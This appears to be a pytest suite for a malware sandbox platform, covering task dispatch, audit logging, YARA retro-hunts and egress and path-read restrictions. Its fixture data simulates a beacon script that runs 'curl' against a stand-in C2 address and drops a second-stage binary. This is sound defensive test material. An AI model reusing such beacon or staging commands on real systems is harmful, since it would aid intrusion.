from __future__ import annotations

import hashlib
import shutil
import subprocess
import time
from pathlib import Path
from unittest.mock import AsyncMock

import pytest
from httpx import ASGITransport, AsyncClient

from app.api.sessions import get_manager, set_manager
from app.cluster.task_queue import ClusterTaskWorker, DetonationTask, PriorityTaskQueue, TaskPriority
from app.cluster.vm_pool import PreWarmedPoolManager
from app.core.config import settings
from app.db.audit import AuditLogger
from app.db.multitenancy import MultiTenantVaultManager
from app.db.vault import ThreatVault, VaultEntry
from app.hypervisor.models import OSProfile
from app.hypervisor.overlay import enforce_base_image_readonly
from app.hypervisor.session_manager import SessionManager
from app.main import app


@pytest.mark.asyncio
async def test_cluster_status_accurate_images_harvester_and_no_fake_pids(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify GET /cluster/status resolves OSProfile images accurately, exposes harvester fields, and omits fake 10000+ PIDs."""
    fake_alpine = tmp_path / "base_linux.qcow2"
    fake_ubuntu = tmp_path / "base_ubuntu.qcow2"
    subprocess.run(["qemu-img", "create", "-f", "qcow2", str(fake_alpine), "32M"], check=True, capture_output=True)
    subprocess.run(["qemu-img", "create", "-f", "qcow2", str(fake_ubuntu), "32M"], check=True, capture_output=True)
    enforce_base_image_readonly(fake_alpine)
    enforce_base_image_readonly(fake_ubuntu)

    monkeypatch.setitem(__import__("app.hypervisor.session_manager", fromlist=["OS_BASE_IMAGES"]).OS_BASE_IMAGES, OSProfile.LINUX_ALPINE, fake_alpine)
    monkeypatch.setitem(__import__("app.hypervisor.session_manager", fromlist=["OS_BASE_IMAGES"]).OS_BASE_IMAGES, OSProfile.LINUX_UBUNTU, fake_ubuntu)

    fresh_pool = PreWarmedPoolManager()
    monkeypatch.setattr("app.api.cluster.global_pool_manager", fresh_pool)
    for slot in fresh_pool.slots.values():
        assert slot.qemu_pid is None
        assert slot.warmup_duration_ms is None
    assert fresh_pool.get_total_stats()["avg_time_to_detonation_ms"] is None

    orig_mgr = get_manager()
    temp_mgr = SessionManager(sessions_dir=tmp_path / "sessions")
    set_manager(temp_mgr)
    try:
        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            resp = await client.get("/api/v1/cluster/status")
            assert resp.status_code == 200
            data = resp.json()

            pools = {p["profile"]: p for p in data["prewarmed_pools"]}
            assert pools["linux_alpine"]["image_installed"] is True
            assert pools["linux_ubuntu"]["image_installed"] is True
            assert pools["linux_mips"]["image_installed"] is True
            assert pools["linux_mips"]["uses_usermode_multiarch"] is True
            assert pools["linux_alpine"]["live_pids"] == []
            assert data["pool_telemetry"]["avg_time_to_detonation_ms"] is None

            harv = data["harvester"]
            assert "feed_mode" in harv
            assert "last_error" in harv
            assert "last_poll_at" in harv
    finally:
        set_manager(orig_mgr)
        shutil.rmtree(tmp_path / "sessions", ignore_errors=True)


@pytest.mark.asyncio
async def test_cluster_task_worker_dispatches_to_session_manager_and_audit_logger(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify ClusterTaskWorker claims a queued task, invokes SessionManager, records session_id, and logs to AuditLogger."""
    fake_alpine = tmp_path / "base_linux.qcow2"
    subprocess.run(["qemu-img", "create", "-f", "qcow2", str(fake_alpine), "32M"], check=True, capture_output=True)
    enforce_base_image_readonly(fake_alpine)
    monkeypatch.setitem(__import__("app.hypervisor.session_manager", fromlist=["OS_BASE_IMAGES"]).OS_BASE_IMAGES, OSProfile.LINUX_ALPINE, fake_alpine)

    mgr = SessionManager(sessions_dir=tmp_path / "sessions")
    pool = PreWarmedPoolManager({"linux_alpine": 1})
    queue = PriorityTaskQueue(max_concurrent_workers=2)
    worker = ClusterTaskWorker(queue=queue)
    audit = AuditLogger(db_path=tmp_path / "audit.db")
    mt_mgr = MultiTenantVaultManager(db_path=tmp_path / "mt.db")

    payload_bytes = b"#!/bin/sh\necho wave50_cluster_sample\n"
    sha = hashlib.sha256(payload_bytes).hexdigest()

    # Mock HypervisorSession.spawn() cleanly without launching full QEMU in unit test
    from app.hypervisor.session_manager import HypervisorSession
    async def _fake_spawn(self) -> None:
        self.status.qemu_pid = 42424
        return None

    monkeypatch.setattr(HypervisorSession, "spawn", _fake_spawn)

    tid = queue.submit_task(
        DetonationTask(
            task_id="",
            tenant_id="default",
            sample_hash=sha,
            sample_bytes=payload_bytes,
            filename="w50_worker.sh",
            profile="linux_alpine",
            priority=TaskPriority.HIGH,
            timeout_sec=60,
            custom_options={"actor_id": "w50_analyst", "actor_role": "analyst", "auto_dispatch": True},
        )
    )

    processed = await worker.process_next_task(
        manager=mgr,
        pool_manager=pool,
        multitenant_manager=mt_mgr,
        audit_logger=audit,
        worker_id="worker-unit-01",
    )
    assert processed is not None
    assert processed.task_id == tid
    assert processed.status == "completed"
    assert processed.session_id and processed.session_id.startswith("sess_cluster_")
    assert mgr.get_session(processed.session_id) is not None
    assert (tmp_path / "sessions" / processed.session_id / "w50_worker.sh").read_bytes() == payload_bytes

    stats = pool.get_total_stats()
    assert isinstance(stats["avg_time_to_detonation_ms"], float)
    assert stats["avg_time_to_detonation_ms"] >= 0.0

    # Verify AuditLogger & MultiTenantVaultManager entries
    audit_rows = [r for r in audit.get_recent(limit=20) if r["user_id"] == "w50_analyst"]
    actions = [r["action"] for r in audit_rows]
    assert "task_dispatched" in actions
    assert "task_completed" in actions
    assert all(r["verified"] is True for r in audit_rows)
    mt_logs = mt_mgr.list_audit_logs(tenant_id="default", limit=10)
    assert any(l.resource_id == tid and l.action == "task_completed" for l in mt_logs)

    # Also verify a queued task without payload fails gracefully
    bad_tid = queue.submit_task(
        DetonationTask(
            task_id="",
            tenant_id="default",
            sample_hash="0" * 64,
            sample_bytes=b"",
            filename="missing.bin",
            profile="linux_alpine",
            priority=TaskPriority.NORMAL,
        )
    )
    bad_res = await worker.process_next_task(
        manager=mgr,
        pool_manager=pool,
        multitenant_manager=mt_mgr,
        audit_logger=audit,
    )
    assert bad_res is not None
    assert bad_res.task_id == bad_tid
    assert bad_res.status == "failed"
    assert "No sample payload available" in (bad_res.error or "")


@pytest.mark.asyncio
async def test_differential_and_retrohunt_across_two_vault_sessions(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify /analysis/differential and /vault/retro_hunt + /purple_team/sessions compare real archived sessions."""
    db_path = tmp_path / "w50_vault.db"
    sess_dir = tmp_path / "sessions"
    sess_dir.mkdir(parents=True, exist_ok=True)

    orig_vault_path = settings.VAULT_DB_PATH
    orig_sess_dir = settings.SESSIONS_DIR
    object.__setattr__(settings, "VAULT_DB_PATH", db_path)
    object.__setattr__(settings, "SESSIONS_DIR", sess_dir)
    ThreatVault.reset_instance()
    vault = ThreatVault.get_instance(db_path=db_path)
    monkeypatch.setattr(ThreatVault, "get_instance", classmethod(lambda cls, *a, **kw: vault))

    orig_mgr = get_manager()
    mgr = SessionManager(sessions_dir=sess_dir)
    set_manager(mgr)

    try:
        vault.archive_entry(
            VaultEntry(
                session_id="sess_w50_alpine",
                created_at=time.time(),
                created_at_iso="2026-12-19T12:00:00Z",
                sample_name="w50_beacon.sh",
                sample_sha256="a" * 64,
                os_profile="linux_alpine",
                verdict_score=95,
                verdict_severity="MALICIOUS",
                full_bundle={
                    "events": [
                        {
                            "seq": 1,
                            "category": "process",
                            "action": "execve",
                            "actor": {"pid": 101, "exe": "/bin/sh", "cmdline": "/bin/sh /tmp/w50_beacon.sh"},
                        },
                        {
                            "seq": 2,
                            "category": "process",
                            "action": "execve",
                            "actor": {"pid": 102, "exe": "/usr/bin/curl", "cmdline": "curl http://198.51.100.50/gate.php"},
                        },
                    ],
                    "network_sinks": [
                        {"type": "http", "request": "GET http://198.51.100.50/gate.php", "bytes": 512, "sni": "198.51.100.50"},
                    ],
                    "dropped_artifacts": [
                        {"name": "stage2.elf", "path": "/tmp/stage2.elf", "sha256": "b" * 64},
                    ],
                },
            )
        )
        vault.archive_entry(
            VaultEntry(
                session_id="sess_w50_ubuntu",
                created_at=time.time(),
                created_at_iso="2026-12-19T12:02:00Z",
                sample_name="w50_beacon.sh",
                sample_sha256="a" * 64,
                os_profile="linux_ubuntu",
                verdict_score=20,
                verdict_severity="CLEAN",
                full_bundle={
                    "events": [
                        {
                            "seq": 1,
                            "category": "process",
                            "action": "execve",
                            "actor": {"pid": 201, "exe": "/bin/bash", "cmdline": "/bin/bash /tmp/w50_beacon.sh"},
                        }
                    ],
                    "network_sinks": [],
                    "dropped_artifacts": [],
                },
            )
        )

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            diff_resp = await client.post(
                "/api/v1/analysis/differential",
                json={"session_a_id": "sess_w50_alpine", "session_b_id": "sess_w50_ubuntu"},
            )
            assert diff_resp.status_code == 200
            diff = diff_resp.json()
            assert diff["profile_a"] == "linux_alpine"
            assert diff["profile_b"] == "linux_ubuntu"
            assert diff["score_delta"] == 75
            assert any(n["destination"] == "198.51.100.50" and n["diff_status"] == "unique_a" for n in diff["network_diff"])
            assert any(f["path"] == "/tmp/stage2.elf" and f["diff_status"] == "unique_a" for f in diff["file_diff"])

            yara_resp = await client.post(
                "/api/v1/vault/retro_hunt",
                json={
                    "rule_type": "yara",
                    "rule_content": 'rule W50_C2 { strings: $a = "198.51.100.50" condition: $a }',
                    "max_sessions": 20,
                },
            )
            assert yara_resp.status_code == 200
            assert yara_resp.json()["matched_sessions_count"] == 1
            assert yara_resp.json()["matches"][0]["session_id"] == "sess_w50_alpine"

            pt_sess_resp = await client.get("/api/v1/purple_team/sessions")
            assert pt_sess_resp.status_code == 200
            pt_list = pt_sess_resp.json()
        assert pt_list[0]["session_id"] in ("sess_w50_alpine", "sess_w50_ubuntu")
        assert any(x["session_id"] == "reference_apt29" for x in pt_list)
    finally:
        set_manager(orig_mgr)
        object.__setattr__(settings, "VAULT_DB_PATH", orig_vault_path)
        object.__setattr__(settings, "SESSIONS_DIR", orig_sess_dir)
        ThreatVault.reset_instance()


@pytest.mark.asyncio
async def test_cluster_task_blocks_arbitrary_sample_path_and_unauthorized_egress(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Cluster queue must reject unprivileged controlled_egress and out-of-bounds sample_path reads."""
    from app.cluster.task_queue import DetonationTask, resolve_task_sample_bytes
    from app.core.config import settings

    secret_file = tmp_path / "secret_host_file.txt"
    secret_file.write_text("SECRET_DO_NOT_READ", encoding="utf-8")

    task = DetonationTask(
        task_id="task_w50_oob",
        tenant_id="default",
        sample_hash="",
        filename="secret_host_file.txt",
        profile="linux_alpine",
        custom_options={"sample_path": str(secret_file)},
    )
    resolved_bytes, _ = resolve_task_sample_bytes(task)
    assert resolved_bytes == b""

    orig_auth = settings.AUTH_ENABLED
    orig_egress = settings.ALLOW_CONTROLLED_EGRESS
    monkeypatch.setenv("MALVIM_TEST_AUTH_BYPASS", "0")
    object.__setattr__(settings, "AUTH_ENABLED", True)
    object.__setattr__(settings, "ALLOW_CONTROLLED_EGRESS", False)

    try:
        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            resp = await client.post(
                "/api/v1/cluster/tasks",
                headers={"X-API-Key": settings.ANALYST_API_KEY},
                json={
                    "sample_hash": "0" * 64,
                    "filename": "probe.sh",
                    "profile": "linux_alpine",
                    "custom_options": {"network_mode": "controlled_egress"},
                },
            )
            assert resp.status_code == 403, resp.text
    finally:
        object.__setattr__(settings, "AUTH_ENABLED", orig_auth)
        object.__setattr__(settings, "ALLOW_CONTROLLED_EGRESS", orig_egress)
